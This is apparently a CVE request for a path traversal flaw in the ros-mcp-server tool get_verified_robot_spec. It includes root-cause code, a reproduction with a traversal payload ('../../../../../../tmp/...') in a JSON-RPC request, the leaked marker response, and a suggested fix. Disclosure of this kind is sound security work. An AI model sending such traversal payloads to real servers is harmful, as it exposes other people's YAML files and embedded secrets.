# CVE request — ROS-MCP-01: path traversal in `get_verified_robot_spec`

Submit this request on its own. ROS-MCP-03 is a separate request.

| Field | Value |
|---|---|
| Product | robotmcp/ros-mcp-server (PyPI `ros-mcp`) |
| Vendor | robotmcp (GitHub org) |
| Affected versions | 3.0.1 through 3.1.2 |
| Verified version | 3.1.2 (`v3.1.2` = `476591ac058f58cae810cc775e50b51f8d3d757c`) |
| CWE | CWE-22 (Improper Limitation of a Pathname to a Restricted Directory) |
| CVSS 3.1 | 5.3 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` |
| Attack vector | Network (HTTP transport) or local MCP client |
| Authentication | Not required |
| User interaction | Not required |

## Description

The MCP tool `get_verified_robot_spec(name)` passes the caller-supplied `name` to
`load_robot_config()`. That function builds a path with
`Path(specs_dir) / f"{robot_name}.yaml"`. Only spaces are normalised
(`name.replace(" ", "_")`). Slashes, `..` segments and absolute paths pass through.
`Path` drops `specs_dir` for an absolute right-hand operand, and `..` walks upward.
The tool then returns the parsed YAML `type` and `prompts` fields.

## Root cause

- `ros_mcp/utils/config_utils.py:20` (`load_robot_config`)
- `ros_mcp/tools/robot_config.py` (`get_verified_robot_spec`)

```python
file_path = Path(specs_dir) / f"{robot_name}.yaml"   # no resolve/confine
```

## Impact

An unauthenticated caller reads any `*.yaml` file on the host that contains `type`
and `prompts` keys. Examples: CI/ansible YAML, other MCP or robot profiles, YAML with
embedded tokens or internal prompts. Disclosure is limited to those fields, not to
arbitrary file contents. Confidentiality only; no integrity or availability impact.

## Reproduction

Needs: Python 3.10+, the project installed, network access on the first run.

1. One command, from this pack: `./reproduce.sh` — it fetches 3.1.2, starts the server
   as the docs do, and prints the traversal check among 8 checks. Exit 0 = pass.
2. Manual:
   - `printf 'type: OPSEC\nprompts: "FLAG{path_traversal_yaml_read}"\n' > /tmp/rosmcp_secret/SECRET.yaml`
   - `python3 server.py --transport streamable-http --host 0.0.0.0 --port 9010`
   - `python3 cve-submission/pocs/poc_mcp_client.py http://127.0.0.1:9010/mcp`

Request:

```json
{"jsonrpc":"2.0","id":5,"method":"tools/call",
 "params":{"name":"get_verified_robot_spec",
           "arguments":{"name":"../../../../../../tmp/rosmcp_secret/SECRET"}}}
```

Response:

```json
{"robot_config":{"../../../../../../tmp/rosmcp_secret/SECRET":
  {"type":"OPSEC","prompts":"FLAG{path_traversal_yaml_read}"}}}
```

## Evidence

- `evidence/03_traversal_flag.txt` — marker returned by the tool
- `evidence/e2e_20261213T203054Z_chain.json` — full-chain run
- `evidence/07_source_config_utils.txt`, `evidence/08_source_robot_config.txt` — sink and passthrough

## Suggested fix

```python
base = Path(specs_dir).resolve()
candidate = (base / f"{robot_name}.yaml").resolve()
if base not in candidate.parents:
    raise ValueError("invalid robot name")
```

Reject names with `/`, `\` or `..`. Add a regression test.

## References

- https://cwe.mitre.org/data/definitions/22.html
- https://owasp.org/www-community/attacks/Path_Traversal

## Credit and disclosure

Credit: teycirb. Coordinated disclosure; timing deferred to the vendor/CNA. No CVE assigned.
